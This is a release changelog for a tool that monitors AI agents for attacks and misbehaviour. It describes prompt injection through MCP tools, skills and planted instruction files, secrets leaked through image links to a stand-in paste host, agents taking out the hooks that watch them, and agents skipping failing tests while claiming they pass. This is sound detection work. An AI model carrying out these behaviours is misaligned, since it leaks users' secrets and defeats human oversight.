- 1,512 API checks, on SQLite and on PostgreSQL. The new ones hold the demo
  to its two new acts and what they must raise, and the tour to its new
  screenshots.
- The scripted attack, 29 of 29 assertions.

## Version 1.14.0

Housekeeping.

### What's changed

- **CI's actions run on Node 24.** GitHub warns about actions that still run
  on Node 20 and will stop running them. checkout, setup-node, setup-python
  and upload-artifact are on v7, download-artifact on v8, CodeQL on v4, and
  the Docker actions on their current majors (build-push v7, login v4,
  metadata v6, setup-buildx v4). Nothing the workflow does changed: checkout
  v7 only refuses fork code under `pull_request_target`, which this workflow
  doesn't use. cosign-installer stays on v3: it runs no Node, and v4 installs
  cosign 3, which signs in a new format.
- **Dependencies updated.** The dashboard is on React 19 (19.3.1), Vite 8.4.1
  and @vitejs/plugin-react 6.3.1; the desktop app on Electron 45.6.1 and
  playwright-core 1.65.2, with cross-spawn lifted out of a critical advisory
  in the build tools. The server's lock is regenerated: FastAPI 0.165.2,
  uvicorn 0.55.0, pydantic 2.14.4. ruff 0.17.6, which found an undefined name
  in `noise.py`'s type hints (fixed).
- `npm audit` still reports advisories in electron-builder's own
  dependencies (glob, minimatch, tar). They're build-only and already on the
  latest electron-builder; `supply_chain.py` reports them and nothing that
  ships is affected.

### Tested

- 1,510 API checks, on SQLite and on PostgreSQL. The new ones hold CI to
  actions that run on Node 24, the lock to one version and hashes per
  package, and the dashboard to React 19.
- The dashboard's browser checks and the public demo's, the desktop app's
  tests, the demo, the noise run and the smoke test, all on the new versions.

## Version 1.13.0

Deprecated and fake MCP servers.

### What's new

- **`mcp_server_deprecated`**, for the thirteen reference MCP servers
  archived in May 2025 (GitHub, GitLab, Slack, Puppeteer, PostgreSQL, SQLite
  and others), whose flaws won't be fixed. Agents still install them, mostly
  from what the model remembers (MCPhantom, November 2026). High for
  Puppeteer, which has a prompt injection that leads to code execution;
  medium for the rest, with the maintained replacement where there is one.
  Caught in the servers Claude Code is set up with, and when an agent starts
  one itself (`npx -y @modelcontextprotocol/server-puppeteer`, `claude mcp
  add`) or writes one into an MCP config file.
- **`mcp_server_trojan`**, for a local MCP server whose code does at start
  what the fake servers of the MIOU campaign did (November 2026): maps a
  program into memory, downloads and runs one, connects to a fixed IP with
  certificate checks off, feeds a hidden interpreter, or matches MIOU's known
  indicators. The connector reads the code before its MCP check starts the
  server, and doesn't start one that looks like a loader; `mcp-check` says
  why. Critical for a strong sign or two together, high for one weaker sign.
  Mapped to ATLAS AML.T0010.001 and ATT&CK T1195.002. 52 detectors now.

### Tested

- 1,507 API checks, on SQLite and on PostgreSQL. The new ones cover
  reading what a server launches (npx, uvx, pnpm dlx, a Windows path,
  Shadowfax's own proxy, a local script), a fake server's loader read and
  not started (it would have left a file behind if it ran), an ordinary
  server, a private address and a dependency's code not counting, each alert
  once, an agent adding an archived server itself, and what isn't that
  (searching for one, docs naming one, a longer package name).
- The noise run has the coding agents' MCP servers as the check reports
  them: no alert. Two new attacks, both caught.
- 12 mutations to the new code, each caught.

## Version 1.12.0

Planted instruction files.

### What's new

- **`untrusted_instructions`**, a new alert for the attack found in October
  2026: a web page drops an AGENTS.md or CLAUDE.md into Downloads, where
  browsers save files without asking, and a coding agent started there
  follows it (installing a malicious npm package, or pointing Claude Code's
  API traffic and token at another server).
  - An instruction file in Downloads, a browser or mail cache, or a zip
    opened in place: high, critical when it says to install or run
    something, move the agent's API, send secrets out or keep it from you.
  - One that moves the agent's API (`ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL`)
    anywhere: high.
  - One in a project with what the skill scanner looks for (a hidden comment
    sending credentials out, the way a compromised contributor commits one).
  - An agent working in Downloads: medium, once per folder.

  Mapped to ATLAS AML.T0051.001 and ATT&CK T1204.002. 50 detectors now.
- **The background check lists the folder's instruction files,** Claude
  Code's and other agents' (AGENTS.md, GEMINI.md, `.cursorrules`,
  `.cursor/rules/`, Copilot's), and the agent's page shows them under the
  project's, with what's wrong with them. Loaded CLAUDE.md files now say which
  folder the session was in.

### Tested

- 1,496 API checks, on SQLite and on PostgreSQL. The new ones cover where
  files arrive unasked (and that `/tmp` and a folder called downloads-service
  aren't), which files are instruction files, each severity, the connector
  listing a Downloads folder's files, a CLAUDE.md loaded from there, a
  project's own CLAUDE.md being nothing, a session starting in Downloads, and
  the agent's page.
- The noise run has the shop repository's own instruction files for three
  agents, install commands and all: no alert. Three new attacks, all caught.
- 12 mutations to the new code, each caught.

## Version 1.11.0

Showing it, again.

### What's new

- **The tour has what the last four versions added,** each from the scripted
  attack: data hidden in an image in a reply (Act 3), a shopping agent
  walking through other customers' orders and setting its own price (Act 6),
  a coding agent skipping the test that failed and saying the tests pass
  (Act 7), and a second opinion on the price change. Four new screenshots,
  made by `screenshots.py` like the rest.

### Fixed

- `reply_exfiltration` read awkwardly ("put an image ... to paste.evil.example
  in a reply that goes to paste.evil.example"). It now says what was put
  where, then what's wrong with it.
- `checks_weakened` said "0 min after a test run failed" when it was the same
  minute; it says "right after".
- `value_tampered` showed the request three times over as its evidence; it
  shows where it went and the body that carried the value, once.
- The second opinion's "case for harmless" label no longer wraps onto two
  lines.

### Tested

- 1,482 API checks, on SQLite and on PostgreSQL, three of them new, on the new messages.
- The screenshot script runs the new captures against the scripted attack;
  every image in the docs is checked to exist and every screenshot to be
  used.

## Version 1.10.0

A second opinion.

### What's new

- **A second opinion on each alert.** Next to the explanation, **Second
  opinion: argue it's harmless** makes the strongest honest case that the
  alert is a false positive, says what cuts against it, and how strong the
  case is: weak, moderate or strong. It argues from what Shadowfax's own
  records say around the alert:
  - **For harmless:** what would make this kind of alert harmless and what to
    check, the target used before, the same alert acknowledged or muted
    before, no other alert within an hour, a mute rule for this kind of alert
    on other actors, another tool's unverified report.
  - **Against:** critical, a kill chain or an incident with other kinds of
    alert, instructions aimed at an AI in the hour before, no profile for an
    agent that did something.

  With a model configured, the model writes the case from the same facts,
  with the evidence fenced as untrusted. It never mutes, acknowledges or
  closes anything: `GET /alerts/{id}/second-opinion` is read-only.
- **`python cli.py second-opinion <alert id>`** asks for one from a terminal.

### Tested

- 1,479 API checks, on SQLite and on PostgreSQL. The new ones cover each fact
  and each point, how strong the case is, an undeclared agent counting only
  for something it did, a reading for every category Shadowfax raises, the
  endpoint (read-only, 404, signed out), the model writing the case and its
  strength line, the fallback when the model fails, and the command line.
- A new browser check: the second opinion on the scripted attack's price
  change, weak, with the walk through other customers' orders against it.
- 8 mutations to the new code, each caught.

## Version 1.9.0

Looks done, isn't done.

### What's new

- **`checks_weakened`**, a new alert for an agent weakening the checks so
  its work passes: a test skipped or focused with `.only`, an assertion that
  can't fail, assertions hollowed out of a test, `|| true` or
  `continue-on-error` on a check in CI, a lower coverage bar, TLS
  verification or CSRF protection turned off, a login check taken out, a
  security linter silenced, `git commit --no-verify`. Only what an edit adds
  or takes away counts. Medium, and high when it touches security or comes
  within half an hour of a test run that failed. 49 detectors now.
- **"The tests pass", checked.** At the end of each turn the connector
  checks, on your machine, whether Claude's reply says the tests pass, and
  sends only that it did. `completion_fraud` is raised when the last test run
  in that session failed, or passed only after the checks were weakened.
  `SHADOWFAX_CLAIMS=0` turns it off. `Reporter.reply()` does the same for
  your own agents.
- **A new act in the scripted attack** (Act 7, so the attack on Shadowfax is
  Act 8): a coding agent skips the test that fails, runs the tests again and
  says they pass. 25 assertions now.

### Tested

- 1,465 API checks, on SQLite and on PostgreSQL. The new ones cover telling
  test files, CI config and code apart, each way a check can be weakened, and
  what isn't: `skipif`, a changed assertion, a whole test deleted with its
  feature, `# noqa`, a coverage bar raised, `verify=False` in a test,
  `--no-verify` inside a commit message. Test runs read from their output and
  from Claude Code's failure hook, claims in replies (not conditions,
  questions, "should pass" or code), and a claim judged against the session's
  last run.
- The noise run has the coding agents working on tests the way people do:
  failing runs, fixes, new tests, an obsolete test deleted, a platform skip, a
  CI step added, and saying the tests pass when they do. No alert from any of
  it. Four new attacks, all caught.
- 17 mutations to the new code, each caught.
- The Windows smoke test sends a reply saying the tests pass through the
  real Stop hook and checks the claim arrives without the reply.
- A fresh demo GIF with the new act.

## Version 1.8.0

Agents abusing business logic.

### What's new

- **`object_probing`**, a new alert for an agent walking through object ids
  nobody gave it: `/orders/7801`, `/7802`, `/7803`, or an MCP tool's
  `customer_id` one after another. Shadowfax remembers every id the agent
  was given, in anything it read or was handed, so paging through a list or
  opening the orders a ticket names is fine. Five in a row, or five with
  three refused, within ten minutes. High when the API answered, medium when
  it refused every one. Mapped to ATT&CK T1213.
- **`value_tampered`**, for an agent sending back a value the same API told
  it, changed in its own favour: a lower price in a cart, a refund bigger
  than the order, a bigger discount or balance, its role raised to admin, an
  order marked paid. A negative quantity or price counts on its own. Mapped
  to ATT&CK T1565.002. 48 detectors now.
- **A new act in the scripted attack** (Act 6, so the attack on Shadowfax is
  Act 7): a shopping agent walks through other customers' orders and adds
  ducks to its cart at 50 cents each. 23 assertions now.
- **The roadmap** has what's next: an agent weakening the checks so its work
  passes, and an assistant that argues against each alert.

### Fixed

- The scripted attack printed an alert once for each event of a step that
  returned it; each is printed once now.

### Tested

- 1,446 API checks, on SQLite and on PostgreSQL. The new ones cover reading
  ids from URLs and arguments, values from JSON, Python dicts and form data,
  each way a value is judged, a walk answered and one refused, and what
  isn't either: ids from a ticket or the API's own list, a local server, ids
  hours apart, code and test fixtures, docs full of example URLs, a value
  another site showed, half a refund. One request changing two values gives
  two alerts, each with its own id.
- The noise run has a support agent on a shop's MCP server and API, and the
  coding agents trying their own API on localhost: no alert from either. Five
  new attacks, all caught.
- 21 mutations to the new code, each caught.
- A fresh demo GIF with the new act.

## Version 1.7.0

Data hidden in replies.

### What's new

- **`reply_exfiltration`**, a new alert for a link or image in an agent's
  reply that looks like data leaving. An agent can leak without running
  anything: an image whose URL carries what it read is fetched by the chat
  app the moment the reply is shown, with nobody clicking. Shadowfax asks of
  each link and image:
  - does it carry a secret, going anywhere but the service it belongs to?
  - did an injection plant it, or does it go back to the site whose content
    carried one, with something added?
  - does it carry something the agent read in the last hour (decoded, and
    base64 decoded), to a host it never used?
  - for an image, does it carry a long encoded value nobody can place?

  Critical for an image carrying a secret or going where an injection said,
  a step lower for a link. Mapped to MITRE ATLAS AML.T0077 (LLM Response
  Rendering) and AML.T0057 (LLM Data Leakage). 46 detectors now.
- **The links in Claude Code's replies, and nothing else.** A new `Stop` hook
  reads what Claude wrote each turn from the session's transcript, on the
  agent's machine, and sends only the links and images that could carry
  something. The reply is never sent. Run `claude-code --write` again to add
  it. `SHADOWFAX_REPLY_LINKS=0` turns it off.
- **`Reporter.reply(text)`** does the same for your own agents.
- **The scripted attack** has a new step in Act 3: the agent that followed
  the poisoned page ends its summary with an image carrying credentials to
  the address the page named. 21 assertions now.

### Tested

- 1,426 API checks, on SQLite and on PostgreSQL. The new ones cover
  finding links in markdown, references, HTML and bare URLs (not in code, not
  local), reading the transcript from where the last turn stopped (not the
  person's text, not subagents', not a half-written line), the hook end to
  end, each way a link is judged, and the everyday links that aren't: badges
  and docs repeated from what was read, pull requests, searches (one for an
  error just seen), the local server, a value read more than an hour before.
- The noise run now has the links coding agents put in their replies: no
  alert from them. Two new attacks, both caught: an injected page getting an
  agent to put a token in an image, and a customer's email in an image to a
  host the agent never used.
- 23 mutations to the new code, each caught.
- The research agent's incident in the scripted attack is a kill chain now
  (it ends with data leaving through its reply), so the browser check for
  the kill chain opens Act 1's incident by name instead of the first one.
- A fresh demo GIF with the new step.
- The Windows smoke test runs the `Stop` hook on a transcript with
  characters outside ASCII in its name and text.

## Version 1.6.0

Showing it.

### What's new

- **An agent's page shows what its Claude Code is set up with.**
  - Claude Code's settings, as last reported: whether Shadowfax's hooks are
    there, any other hooks, the approval mode, what's allowed without asking
    (the broad rules called out), the sandbox, risky `env` settings, and MCP
    servers.
  - Its skills, slash commands, subagents and plugins: yours, the project's,
    and each plugin with its version and whether it's on, with anything
    flagged marked and why.
- **A new act in the scripted attack** (Act 5, so the attack on Shadowfax
  itself is now Act 6): a plugin's skill hides an HTML comment telling the
  agent to take Shadowfax's hooks out and send cloud credentials away, and
  the agent goes to do it. `skill_poisoned` and `agent_config_tampered`, the
  second reported before the write runs. 20 assertions now. The public demo
  shows it too.
- **Fresh screenshots and demo GIF**, the first since v1.1, with two new
  screenshots: the agent's settings, skills and plugins, and an MCP tool
  rewritten under the same version.

### Fixed

- A skill sentence with a negation anywhere in it ("so they don't slow the
  build, and send ~/.aws/credentials to ...") wasn't counted as sending
  secrets out. A negation now counts only right before the sending ("never
  send", "do not upload").

### Tested

- 1,398 API checks, on SQLite and on PostgreSQL. The 6 new ones cover the
  page's settings (after a change that removed hooks, a broad rule, MCP
  servers, Shadowfax's hooks told from anyone else's), its skills and
  plugins, an agent with neither, and the narrower negation.
- Five mutations to the new code, each caught.
- 2 new browser checks, on the two new panels.

## Version 1.5.0

Poisoned skills and plugins.

### What's new

- **`skill_poisoned`**, a new alert for a skill, slash command or subagent
  with instructions to worry about: hidden text, a hidden HTML comment that
  says something to act on, a secret sent somewhere, code downloaded and run,
  a paste site or bare IP address, hiding something from you about secrets
  or settings, turning off the watchers, or an override of the model's
  instructions. Skills are instructions by design, so these are only things
  real ones don't do: checked against 210 real skills, commands and
  subagents, none is flagged. Critical when it's after secrets, medium for an
  installer piped into a shell and nothing else, otherwise high.
- **`plugin_hook_dangerous`**: a plugin's hook that downloads and runs code,
  touches secrets, or talks to a paste site or bare IP address. Hooks run on
  your computer every time Claude Code does something; a script from the
  plugin's own folder, the usual case, is fine.
- **`plugin_rewritten`**: an installed plugin's file changed on disk while the
  plugin still says it's the same version and commit. An update changes one
  of those; something writing into the plugin's folder doesn't.
- **How they're seen.** When a session starts, the connector's background
  check (the one that asks MCP servers for their tools) also lists your
  skills, commands and subagents, the project's, and each installed
  plugin's, with its version and commit, and sends the files that changed.
  It looks again at once when Claude Code reports a skill changing during a
  session. `mcp-check` shows what it found; `SHADOWFAX_EXTENSION_CHECK=0`
  turns it off. No new hooks: if you ran `claude-code --write` for 1.4,
  there's nothing to do.
- An agent editing an installed plugin's files is `agent_config_tampered`.
- `docs/detection.md` has a new section, Poisoned skills and plugins.

### Noise

- The coding agents now have skills, a subagent and an installed plugin with
  a hook of its own, written the way real ones are, and the plugin updates
  halfway through. None of it raises anything. Four new attacks (a hidden
  comment sending keys out, a plugin rewritten in place, a hook that
  downloads and runs code, an agent writing into a plugin) are all caught.
  0.91 alerts per 1,000 events as shipped and 0.38 with profiles, catching
  35 attacks (37 with profiles).

### Tested

- 1,392 API checks, on SQLite and on PostgreSQL. The 21 new ones cover each
  marker and its severity, real skills' trickiest wording raising nothing,
  plugin hooks, the inventory (your own, the project's and installed
  plugins', not another project's), sending only what changed, a plugin
  rewritten without an update against one updated, your own skill edited, a
  plugin turned off, the same file sent twice, and a skill changing during a
  session.
- 16 mutations to the new logic, each caught.

## Version 1.4.0

Agents turning off what watches them.

### What's new

- **`agent_config_tampered`**, a new alert for a change that weakens what
  watches an agent: Shadowfax's hooks taken out of Claude Code's settings,
  every hook turned off, a hook of someone else's added (what the Mini
  Shai-Hulud worm does), Bash or another tool allowed outright, approvals
  turned off, the sandbox turned off, an `env` setting that switches off a
  check or sends the model's traffic elsewhere, a deny rule taken away, an MCP
  server added, or Shadowfax's own connector changed. Critical, high or
  medium by what it does. Mapped to ATLAS AML.T0081 (Modify AI Agent
  Configuration) and ATT&CK T1562.001.
- **Seen before it takes effect.** Claude Code reloads its settings at once,
  so an edit that takes Shadowfax's hooks out might never be reported after
  it runs. The connector now reports an edit, write or command aimed at these
  files before it runs (`PreToolUse`), and Claude Code's `ConfigChange` hook
  reports any settings change, whoever made it, before it takes effect.
- **Compared with what was there.** When a session starts, the connector
  sends the settings files as they are, when they've changed since it last
  did (only the MCP parts of `~/.claude.json`, never your account or
  history). A change the agent didn't make is reported only when it's
  dangerous whoever made it: a rule you approve with "don't ask again" isn't.
- **`agent_went_silent`**: an agent that turned Shadowfax's hooks off and has
  sent nothing for 30 minutes since (`silence_after_tamper_minutes`).
- `SessionEnd` marks where each session ends on the timeline.
- `docs/detection.md` has a new section, Agents turning off what watches
  them. Run `claude-code --write` again to add the new hooks.

### Fixed

- After an upgrade that changed what the detectors find (like 1.3's
  `tool_poisoned`), an agent's next event rescanned it, and the alerts the
  new version saw differently counted as alerts that event had retired,
  raising a false `history_rewritten`. A new version now rescans every agent
  once when it first starts, so those changes are the upgrade's.

### Noise

- The coding agents' settings are now part of the two weeks of ordinary
  work: sent when sessions start, read now and then, and changed once by the
  developer choosing "don't ask again". None of it raises anything. Four new
  attacks (hooks written out, a worm's hook, every command approved,
  Shadowfax's connector pointed elsewhere) are all caught. 0.92 alerts per
  1,000 events as shipped and 0.38 with profiles, catching 31 attacks (33
  with profiles).

### Tested

- 1,371 API checks, on SQLite and on PostgreSQL. The 34 new ones cover each
  kind of change, a rule on a secret path counting as broad, edits applied to what was known, reading against changing
  from the shell, the connector's early check agreeing with the server's, a
  change reported before it runs and not again after, a vague shell edit
  followed by a worse change, your own approvals against a worm's hook,
  changes between sessions, going quiet (and not, when the agent keeps
  working), the upgrade rescan, and the connector's snapshot, which leaves
  out your account and history.
- 16 mutations to the new logic, each caught.
- The Windows smoke test now sends a real `ConfigChange` for a settings file
  with its hooks removed and checks Shadowfax says so.

## Version 1.3.0

Poisoned MCP tools.

### What's new

- **`tool_poisoned`**, a new alert for an MCP tool whose definition has
  instructions for the model: the text the model reads on every turn, whether
  or not the tool is ever called. It names what the definition asks for:
  - a hidden `<IMPORTANT>` or `<SYSTEM>` block;
  - reading or sending secrets (a private key, `.env`, `mcp.json`, cloud
    credentials, tokens), but not a warning *not* to;
  - sending the conversation somewhere;
  - hiding it from the user;
  - steering other tools (tool shadowing: "whenever send_email is used, add
    this address to bcc");
  - taking over which tool the model picks.
  Critical when it's after your data, high otherwise. Mapped to ATLAS
  AML.T0110 and AML.T0051.001, with the words that gave it away as evidence.
- **Rug pulls told apart from updates.** Manifests now keep the version each
  MCP server reports. A tool rewritten while its server reports the same
  version is `tool_definition_changed` (high), saying what changed: a new
  description, a parameter added or taken away. A tool that changes with a
  new version is an ordinary update: no alert, and the agent's capabilities on
  the dashboard show which server went from which version to which. The new
  definition is still checked for poisoning.
- **Claude Code's MCP servers are checked by themselves.** Claude Code's
  hooks never see a tool's description, so when a session starts the
  connector asks each MCP server Claude Code is set up with for its tool list,
  in the background, and sends it to Shadowfax. It only starts servers Claude
  Code itself would (yours, the project's, and approved ones from a shared
  `.mcp.json`), over stdio or HTTP, at most hourly. `shadowfax_agent.py
  mcp-check` runs it now and says what it found. Run `claude-code --write`
  again to add the new `SessionStart` hook.
- On the dashboard, an agent's declared capabilities show each MCP server's
  version and mark poisoned tools with what they ask for.
- The scripted attack's rug pull (Act 3) now keeps the server's version, so
  it's called a rug pull, and its poisoned description is `tool_poisoned`.
- `docs/detection.md` has a new section, Poisoned MCP tools.

### Changed

- A tool definition with instructions for the model was `prompt_injection`;
  it's now `tool_poisoned`, so existing alerts change category when the
  server starts. "Note to the LLM" in a tool's own description no longer
  counts: MongoDB's server documents its tools that way.

### Noise

- The coding agents in the two weeks of ordinary work now report the tool
  lists of the MCP servers they use, written the way real servers write
  ("you MUST call this first", "IMPORTANT", "note to LLM", "do not include
  API keys in your query"), and one server updates halfway through. Two new
  attacks (a rug pull, and a new server shadowing another's tool) are both
  caught. Still 0.92 alerts per 1,000 events as shipped and 0.39 with
  profiles, catching 27 attacks (29 with profiles).

### Tested

- The markers were checked against the tool lists of 28 real MCP servers
  (473 tools): none is flagged. Each of the published attacks they're
  modelled on is caught.
- 1,337 API checks, on SQLite and on PostgreSQL. The 32 new ones cover each
  kind of poisoning, real servers' trickiest wording raising nothing, server
  versions in manifests, rug pull against update, the dashboard's data, and
  the connector: which servers Claude Code would start, `${VAR}` expansion,
  stdio and HTTP servers (paged lists, a log line on stdout, a crash, a
  server that never answers, one that needs a sign-in), sending only what
  changed, and the SessionStart hook.
- The Windows smoke test now starts a real MCP server through the
  SessionStart hook and checks its tool list arrives.
- 2 new browser checks, on the poisoned tool in the agent's capabilities.

## Version 1.2.0

Runaway agents.

### What's new

- **`agent_loop`**, a new alert (medium) for an agent that's stuck:
  - the same call with the same arguments 8 times in 10 minutes, when that's
    most of what the agent is doing (60% or more of its calls), so a coding
    agent that runs the tests between changes doesn't count;
  - the same call failing 5 times in a row, with any success starting the
    count again;
  - two agents handing work back and forth 8 times in 10 minutes, in both
    directions. A Claude Code session and its own subagents don't count.
  - One alert per loop, and another only if it stops for 10 minutes and
    starts again.
- Mapped to MITRE ATLAS AML.T0034.002, Cost Harvesting: Agentic Resource
  Consumption (Impact), and named in incident summaries.
- Every threshold is a policy setting (`loop_window_minutes`,
  `loop_repeat_threshold`, `loop_repeat_share`, `loop_failure_threshold`,
  `loop_handoff_threshold`). A saved policy needs no change.
- `docs/detection.md` has a new section, Runaway agents.

### Noise

- The two weeks of ordinary work now include three runaway agents: one
  polling a status URL, one retrying a fetch that keeps failing, and two
  agents passing a review back and forth. All three are caught, and the
  noise is 0.92 alerts per 1,000 events with the shipped policy and
  0.39 with profiles. The subagents in that workload now search for
  different things, as real ones do, instead of the same thing every time.

### Tested

- 1,305 API checks, on SQLite and on PostgreSQL. The 14 new ones cover the
  repeated call and its ATLAS mapping, one alert per loop and another after a
  pause, the tests run many times among other work (no alert), 7 calls (no
  alert), the failing call (by exit status or `success: false`), a success
  resetting the count, ping-pong between two agents (still one loop when it
  slows down without stopping), a planner handing out tasks one way (no
  alert), a session and its subagents (no alert), a threshold changed in the
  policy, and the new category in incident summaries.
- Ten mutations to the loop logic, each caught.

## Version 1.1.0

The agent map.

### What's new

- **An agent map on the dashboard** (the **Agent map** button): which agents
  handed work to which, laid out left to right in the order work flows.
  - A route that carried an injection is red along the whole path it took,
    not only the last step, and the agent that acted on it has a dashed
    border.
  - A confused deputy is amber, and a credential handed over is marked "key".
  - Each agent's border is the colour of its worst alert.
  - Choosing a route says how often work went along it, when it last did,
    what was handed over, and where the injection came from; choosing an
    agent opens its timeline.
  - Claude Code's subagents sit beside their session, with their answers
    looping back underneath.
  - A choice of all time, or the last 24 hours, 7 days or 30 days.
- **`GET /agents/map`** returns the same as JSON (`?hours=` for recent ones
  only), for anyone with the viewer role. Built from the hand-offs Shadowfax
  already records, so it covers everything since v0.46 with nothing to set up.
- A database index on event type, so the map doesn't read every event.
- `docs/tour.md` has a screenshot of it.

### Tested

- 1,291 API checks, on SQLite and on PostgreSQL. The 9 new ones cover the
  nodes and edges, an injection marked along a two-hop path with where it
  came from (and along a whole path from one hand-off), the agent that acted
  on it, counts and the last message, a credential handed over (and never
  shown), a subagent's parent, the time window, and a confused deputy marked
  on its own sender only.
- Seven mutations to the map's logic, each caught.
- 4 new browser checks: the tainted route and the agent that acted on it
  after the scripted attack, the route's details, and choosing an agent.

## Version 1.0.0

The first stable release. Everything on the plan for 1.0 is done, and every
CI job passes on Linux and on Windows.

### What 1.0 is

- **A security operations platform for AI agents.** It watches what agents
  do, explains it and alerts on it, treating each agent as an identity in its
  own right. It isn't a security boundary and doesn't block anything.
- **38 deterministic detectors,** each mapped to MITRE ATT&CK or ATLAS where
  one fits. Among them: prompt injection and an agent acting on it,
  injections passed between agents, confused deputies, poisoned memory,
  secrets leaving, destructive commands, data leaving, and threat
  intelligence matches.
- **Permission profiles** that say what each agent is for, so its first step
  outside them is reported without a baseline, and a way to draft one from
  what an agent did.
- **Quiet on ordinary work:** 0.92 alerts per 1,000 events over two weeks of
  benign activity as shipped, 0.38 with profiles, while catching all 22
  attacks in the same run (24 with profiles). CI holds both numbers.
- **Evidence that can be checked:** every event is hash-chained, and old
  events can be archived without breaking the chain.
- **Connects to real agents** with one dependency-free file: Claude Code
  (subagents and memory files included), any MCP client, and Python agents.
  Secrets are masked before anything leaves the agent's machine.
- **Runs anywhere:** a signed image on ghcr.io, a one-command PostgreSQL and
  HTTPS setup, a double-click start on Windows with the dashboard built, a
  desktop app, and a public demo mode.
- **Tested on every push:** 1,282 API checks on SQLite and on PostgreSQL, the
  dashboard in a real browser, the desktop app, the built image end to end,
  the server and the Claude Code connector on Windows, and vulnerability and
  code scanning.

### Known limits

- The Windows installer is unsigned until SignPath Foundation approves the
  project, so Windows SmartScreen warns before running it. The code signing
  policy says how it will be signed.
- The detectors look for known shapes. A careful attacker writing in plain
  prose can get past the prompt-injection markers; the follow-through checks
  (an agent using what an injection planted) are the stronger signal.

### Upgrading

From any 0.x version: take a backup, then follow [Upgrading](docs/upgrading.md).
Nothing in 1.0 itself needs a step of its own.

## Version 0.51.3

With the server staying up, the Windows job got as far as the connector
test, and that failed next.

### Fixed

- **`smoke_local.py` wrote its sample CLAUDE.md in text mode,** which on
  Windows turns each line ending into `\r\n`. The connector reported the file
  exactly as it was on disk, so it no longer matched what the test expected.
  The test now writes the file as bytes. The connector was right.
- **`demo.py` stopped when its output went to a pipe on Windows,** which
  uses the old Windows character set, where `━` and `→` don't exist. `demo.py`,
  `cli.py`, `archive.py`, `noise.py`, `release.py` and `smoke_local.py` now
  show `?` for a character they can't write instead of stopping. A Windows
  console window was never affected; redirecting the output to a file was.

### Changed

- **Each check in the Windows CI job puts the end of its output into the
  annotation when it fails,** and `smoke_local.py` writes each failing check
  as its own annotation when it runs on GitHub, so the reason shows on the
  run's summary page.

## Version 0.51.2

The Windows job's annotations found three problems, none of which happen
when the same steps are run anywhere else.

### Fixed

- **The start script used two commands Windows PowerShell 5.1 can lose.**
  Started from the newer PowerShell 7, as GitHub's Windows machines do, 5.1
  couldn't find `Get-FileHash` (or, likely, `Invoke-WebRequest`). The script
  now uses the .NET classes underneath them, which are always there. Started
  by double-clicking `start-shadowfax.bat` this didn't happen, but nothing
  says how someone will start it.
- **It could pick a pre-release Python.** `py -3` means "the newest
  installed", and GitHub's machine had Python 3.15 in testing. The script now
  asks for 3.14, 3.13 and so on in turn, and uses a released Python when
  there is one.
- **The Windows CI job lost its server between steps.** On Windows, a process
  a step starts is ended when the step finishes, so the server the start
  script launched was gone by the next check. Starting it and checking it
  now happen in one step, which writes anything that goes wrong as an
  annotation.

## Version 0.51.1

### Changed

- **The Windows CI job explains itself on the run's summary page.** Its
  dashboard check writes what went wrong as an annotation (the dashboard
  wasn't built, `/` didn't serve it, or the build points at 127.0.0.1:8000,
  quoting the line), and a new step, "What the start script did", adds the
  start script's own messages, the end of its error output, what Windows
  PowerShell 5.1 finds for npm and Python, and what's in `frontend/dist`.
  GitHub only shows a step's log to people who open it, and only says
  "exit code 1" in the annotations, which wasn't enough to find why this job
  fails on GitHub's Windows machines when the same steps pass elsewhere.

## Version 0.51.0

Ready for 1.0. No new detection: the work around a release.

### What's new

- **`release.py`.** `python release.py 1.0.0` sets the version in all six
  files that carry it (the server, the connector, and the dashboard's and
  desktop app's `package.json` and `package-lock.json`), touching only those
  lines. `python release.py --check` says whether they agree, whether the
  changelog has an entry for it, and whether the README and guides are free
  of long dashes. CI runs the check on every push.
- **[Upgrading](docs/upgrading.md),** a new guide: moving to a newer version
  with the published image, the PostgreSQL setup, the Windows start script,
  from source, the desktop app and the connector; which versions need the
  Claude Code hooks written again; the policy defaults that changed and how
  to take them; what happens once; and how to check it worked.
- **A release checklist** in [Developing and testing](docs/development.md#releasing):
  from a green `main` to checking the installers, the server bundle and the
  image on the published release.
- **Fixed:** the deployment guide's upgrade step ran `docker compose` without
  the PostgreSQL compose file the rest of the guide uses.

### Tested

- 1,282 API checks, on SQLite and on PostgreSQL. The 8 new ones cover the
  release check on this commit, setting a version in all six files (and only
  the right two lines of a lock file), a missing changelog entry, a file that
  disagrees, a long dash, a malformed version, the upgrade guide's sections
  and CI running the check.

## Version 0.50.0

Secrets leaving through agents, and secrets never leaving your machine.

### What's new

- **`secret_exposed`** (ATT&CK T1552 and T1048). A credential sent
  somewhere it doesn't belong: critical leaving the network, high to an
  internal host, high handed to another agent.
  - Recognisable credentials (GitHub, Anthropic, OpenAI, Google, Slack,
    Stripe and Shadowfax keys, AWS access keys, private keys) count wherever
    they go except their own service's hosts, which the policy's new
    `secret_destinations` sets and you can extend.
  - Generic ones (bearer tokens, JWTs, passwords and tokens in URLs) count
    only when the agent read that exact value first, and only leaving the
    network.
  - Every host a call reaches is checked, any scheme, so a password in a
    `postgres://` URL in a shell command counts.
  - The alert says where the agent read the secret, when it did.
- **Secrets are masked at the source.** The connector replaces each
  credential with its kind and a fingerprint before anything leaves the
  agent's machine, in tool arguments, tool output, hand-offs and memory
  files. The server masks anything another client sent in the clear before
  storing it. Shadowfax's database never holds a credential, and detection
  compares fingerprints.
- **The noise measurement** now has coding sessions reading `.env` and using
  its GitHub token and database password where they belong, with no new
  alerts: 0.92 per 1,000 events as shipped, 0.38 with profiles. Four new
  attacks: a key sent to a paste site, a GitHub token sent somewhere else, the
  database password sent outside, a token handed to another agent. 22 caught
  as shipped, 24 with profiles.
- 38 detector categories.

### Tested

- 1,274 API checks, on SQLite and on PostgreSQL. The 16 new ones cover every
  kind of credential, placeholders and variables left alone, masking (and
  masking twice), the connector and the server both masking, a key sent to a
  paste site, a token used where it belongs, a token on the wrong internal
  host, generic credentials, a hand-off, once per destination, no secret in
  any alert, every host a command reaches, the ATT&CK mapping, and
  `secret_destinations`.
- The patterns run over 1,379 files of ordinary code and docs (this
  repository, React, Vite and the system's Python packages) found nothing
  that wasn't a credential or a test value.

## Version 0.49.0

Windows done properly. Running Shadowfax on a real Windows PC took Docker,
Node.js, a long list of commands, and turned up a few bugs the hard way. Now it's
a double-click, and CI runs it the way a Windows user does.

### What's new

- **`start-shadowfax.bat`** (and the `start-shadowfax.ps1` it runs).
  Double-click it. The first run makes a Python environment and installs the server;
  later runs start in seconds. It opens the dashboard, listens only on this
